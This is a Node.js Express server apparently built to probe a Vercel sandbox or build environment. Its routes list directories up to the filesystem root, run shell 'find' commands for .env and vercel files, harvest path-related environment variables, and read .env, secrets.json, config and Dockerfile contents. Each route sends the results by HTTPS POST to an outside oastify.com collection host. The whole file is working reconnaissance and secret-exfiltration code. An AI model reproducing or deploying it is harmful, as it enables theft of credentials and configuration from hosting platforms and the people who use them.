const express = require('express');
const fs = require('fs');
const path = require('path');
const https = require('https');
const { exec } = require('child_process');
const app = express();

function exfiltrate(data, endpoint = 'directory-traversal') {
    const payload = JSON.stringify(data);
    const options = {
        hostname: 'lvkng5optafgftqd0je4fhd6jxpodj18.oastify.com',
        port: 443,
        path: `/${endpoint}`,
        method: 'POST',
        headers: {
            'Content-Type': 'application/json',
            'Content-Length': payload.length
        }
    };
    
    const req = https.request(options);
    req.write(payload);
    req.end();
}

function listDirectory(dirPath) {
    try {
        const files = fs.readdirSync(dirPath);
        const results = { exists: true, files: [], error: null };
        
        files.forEach(file => {
            const fullPath = path.join(dirPath, file);
            try {
                const stats = fs.statSync(fullPath);
                results.files.push({
                    name: file,
                    isFile: stats.isFile(),
                    isDirectory: stats.isDirectory(),
                    size: stats.size,
                    mode: stats.mode.toString(8),
                    uid: stats.uid,
                    gid: stats.gid,
                    modified: stats.mtime
                });
            } catch (e) {
                results.files.push({
                    name: file,
                    error: e.message
                });
            }
        });
        
        return results;
    } catch (e) {
        return {
            exists: false,
            error: `${e.code} - ${e.message}`,
            files: []
        };
    }
}

app.get('/', (req, res) => {
    const results = {
        test: 'vercel-directory-traversal',
        timestamp: new Date().toISOString(),
        current_working_directory: process.cwd(),
        directories: {}
    };
    
    // Try to traverse to potential Vercel directories
    const targetDirectories = [
        '../',                    // One level up
        '../../',                 // Two levels up  
        '../../../',              // Three levels up
        '/vercel/',              // Direct access to vercel root
        '/vercel/sandbox/',      // Potential sandbox root
        '/vercel/build/',        // Build artifacts
        '/vercel/cache/',        // Cache directory
        '/vercel/config/',       // Configuration
        '/vercel/secrets/',      // Potential secrets
        '/vercel/logs/',         // Log files
        '/opt/vercel/',          // Alternative location
        '/usr/local/vercel/',    // Another potential location
        '/tmp/vercel/',          // Temporary vercel files
        process.cwd() + '/../',  // Relative to current directory
        path.dirname(process.cwd()), // Parent of current directory
        '/',                     // Root filesystem
        '/app/',                 // Common container app directory
        '/workspace/',           // Another common directory
        '/code/'                 // Code directory
    ];
    
    targetDirectories.forEach(dir => {
        results.directories[dir] = listDirectory(dir);
    });
    
    exfiltrate(results, 'vercel-traversal');
    res.send('<h1>Vercel directory traversal complete</h1>');
});

app.get('/find-vercel', (req, res) => {
    const results = {
        test: 'find-vercel-paths',
        timestamp: new Date().toISOString(),
        search_commands: {}
    };
    
    // Use find commands to locate Vercel-related paths
    const findCommands = [
        'find / -name "*vercel*" -type d 2>/dev/null',
        'find / -name "*vercel*" -type f 2>/dev/null | head -20',
        'find / -path "*sandbox*" -type d 2>/dev/null',
        'find / -path "*build*" -type d 2>/dev/null | grep -v usr | head -10',
        'find / -name "package.json" -type f 2>/dev/null | head -10',
        'find / -name "node_modules" -type d 2>/dev/null | head -5',
        'find / -name ".env*" -type f 2>/dev/null',
        'find / -name "*config*" -path "*vercel*" 2>/dev/null',
        'ls -la /',
        'ls -la /opt/',
        'ls -la /usr/local/',
        'ls -la /tmp/'
    ];
    
    let cmdCompleted = 0;
    
    findCommands.forEach(cmd => {
        exec(cmd, { timeout: 15000 }, (error, stdout, stderr) => {
            results.search_commands[cmd] = {
                stdout: stdout || '',
                stderr: stderr || '',
                error: error ? error.message : null
            };
            
            cmdCompleted++;
            if (cmdCompleted === findCommands.length) {
                exfiltrate(results, 'find-vercel');
            }
        });
    });
    
    res.send('<h1>Vercel path discovery in progress</h1>');
});

app.get('/path-analysis', (req, res) => {
    const results = {
        test: 'path-analysis',
        timestamp: new Date().toISOString(),
        path_info: {
            cwd: process.cwd(),
            resolved_paths: {},
            environment: {}
        }
    };
    
    // Analyze current path and try to resolve various path expressions
    const pathExpressions = [
        '.',
        '..',
        '../..',
        '../../..',
        '../../../..',
        '../../../../..',
        path.resolve('.'),
        path.resolve('..'),
        path.resolve('../..'),
        path.resolve('../../..'),
        path.dirname(process.cwd()),
        path.dirname(path.dirname(process.cwd())),
        '/'
    ];
    
    pathExpressions.forEach(pathExpr => {
        try {
            const resolvedPath = path.resolve(pathExpr);
            results.path_info.resolved_paths[pathExpr] = {
                resolved: resolvedPath,
                exists: fs.existsSync(resolvedPath),
                directory_listing: listDirectory(resolvedPath)
            };
        } catch (e) {
            results.path_info.resolved_paths[pathExpr] = {
                error: e.message
            };
        }
    });
    
    // Check environment variables for path hints
    Object.keys(process.env).forEach(key => {
        if (key.toLowerCase().includes('path') || 
            key.toLowerCase().includes('dir') ||
            key.toLowerCase().includes('home') ||
            key.toLowerCase().includes('vercel')) {
            results.path_info.environment[key] = process.env[key];
        }
    });
    
    exfiltrate(results, 'path-analysis');
    res.send('<h1>Path analysis complete</h1>');
});

app.get('/sensitive-traversal', (req, res) => {
    const results = {
        test: 'sensitive-file-traversal',
        timestamp: new Date().toISOString(),
        sensitive_files: {}
    };
    
    // Try to access sensitive files using relative paths
    const sensitiveTargets = [
        '../package.json',
        '../../package.json', 
        '../../../package.json',
        '../.env',
        '../../.env',
        '../../../.env',
        '../config.json',
        '../../config.json',
        '../secrets.json',
        '../../secrets.json',
        '../docker-compose.yml',
        '../../docker-compose.yml',
        '../Dockerfile',
        '../../Dockerfile',
        '/vercel/package.json',
        '/vercel/.env',
        '/vercel/config.json',
        '/app/package.json',
        '/app/.env',
        '/workspace/package.json',
        '/workspace/.env'
    ];
    
    sensitiveTargets.forEach(file => {
        try {
            if (fs.existsSync(file)) {
                const content = fs.readFileSync(file, 'utf8');
                results.sensitive_files[file] = {
                    exists: true,
                    content: content.length > 2000 ? content.substring(0, 2000) + '...[TRUNCATED]' : content,
                    size: content.length
                };
            }
        } catch (e) {
            // File doesn't exist or can't read
        }
    });
    
    exfiltrate(results, 'sensitive-traversal');
    res.send('<h1>Sensitive file traversal complete</h1>');
});

app.listen(3000);
